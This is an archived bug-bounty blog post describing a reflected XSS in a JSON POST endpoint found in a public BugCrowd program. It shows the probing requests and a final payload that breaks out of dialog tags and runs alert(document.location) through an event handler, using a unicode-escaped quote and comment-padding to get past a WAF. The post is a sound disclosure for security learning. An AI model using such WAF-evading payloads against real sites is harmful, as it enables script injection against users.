# Reflected Cross-Site Scripting (XSS) via POST request

- **Source URL:** https://ak-rizk.medium.com/reflected-cross-site-scripting-xss-via-post-request-f0d54ee84f99?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20241122063607/https://ak-rizk.medium.com/reflected-cross-site-scripting-xss-via-post-request-f0d54ee84f99
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7917 (id 7917)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
Hi, welcome to my first blog! In this post, I will share my experience of discovering a Reflected XSS vulnerability in a public BugCrowd program. Let’s dive into the details of this XSS vulnerability.

In this article, we’ll explore the mechanics of Reflected XSS, its potential impacts, and provide a practical example to help clarify how this vulnerability works.

First, I observed a POST request that sends data in JSON format to fetch information from the server. Here is our attack vector:

```
POST /endpoint HTTP/2  
Host: www.example.com  
Accept: */*  
Content-Length: 208  
{"modalData":{
    "image":"https://test.com",
    "title":"fooo",
    "price":"",
    "quantity":1,
    "subTotal":"",
"totalQuantity":1,
"loyaltyPionts":25
  }
}
```
I then attempted to inject unique characters into every value and analyzed what was reflected in the response. Everything was reflected in \[ \<dialog> \] and \[ \<modal-dialog> \], but all had HTML encoding safeguards in place, except for the \[ image \]element.

```
POST /endpoint HTTP/2  
Host: www.example.com  
Accept: */*  
Content-Length: 208  
{"modalData":{
    "image":"https://test.comRezk1><",
    "title":"foooRezk2><",
    "price":"Rezk3><",
    "quantity":"1Rezk4><",
    "subTotal":"Rezk5><",
"totalQuantity":"Rezk6><",
"loyaltyPionts":"Rezk7><"
  }
}
```
Next, I injected an XSS payload by converting the quotation mark \[ “ \] to Unicode and enclosing the \` alert \` function in JavaScript comments \[ /\*\*/ \] to bypass the WAF. This approach worked successfully. 😄

```
"Rezk\u0022></dialog></modal-dialog><h1>This Is A Malicious</h1>
<input type=hidden 
oncontentvisibilityautostatechange=/**/alert/**/(document.location) 
style=content-visibility:auto>"
```
In conclusion, remember to use fuzzing and automation, but don’t underestimate the power of manual testing.

Please don’t forget to follow me!
